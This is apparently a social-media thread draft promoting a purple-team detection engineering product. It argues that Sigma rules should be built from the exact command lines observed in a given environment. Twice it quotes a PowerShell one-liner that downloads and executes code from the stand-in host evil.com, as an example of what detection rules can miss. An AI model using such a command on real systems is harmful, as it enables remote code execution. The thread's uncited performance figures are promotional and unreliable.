# Twitter/X Post 7: WHY_DO_PEOPLE (8.8x Reach)
**Format:** `Why Do People [Common Habit]?`
**Type:** Thread (5 tweets)
**Hashtags:** #DetectionEngineering #Sigma #PurpleTeam #Vorsyghta

---

## Thread

**Why do people write Sigma rules against ATT&CK definitions instead of actual command lines executed in their environment?** 🧵

1/ ATT&CK says "PowerShell." Your env runs `pwsh -c "IEX (iwr evil.com)"`. Your rule for `powershell.exe -enc` misses it.

2/ This happens 77% of the time. Not because rules are bad. Because there's no feedback loop between Red execution and Blue detection.

3/ **Vorsyghta's way:** Red executes → Blue alerts → Purple correlates → Sigma generated with *exact command line* as test case.

4/ Rules that work in *your* environment, not theoretical rules that work in a lab.

5/ 14 minutes end-to-end. Old way: 72 hours.

#DetectionEngineering #Sigma #PurpleTeam #Vorsyghta

---

## Single Tweet Version

**Why do people write Sigma against ATT&CK definitions instead of actual command lines?**

ATT&CK: "PowerShell" → Rule: `powershell.exe -enc`
Reality: `pwsh -c "IEX (iwr evil.com)"` → **Rule MISSES**

Vorsyghta: Red executes → Blue alerts → Sigma with *exact command* as test case.
Rules for YOUR environment. 14 mins vs 72 hours.

#DetectionEngineering #Sigma #PurpleTeam #Vorsyghta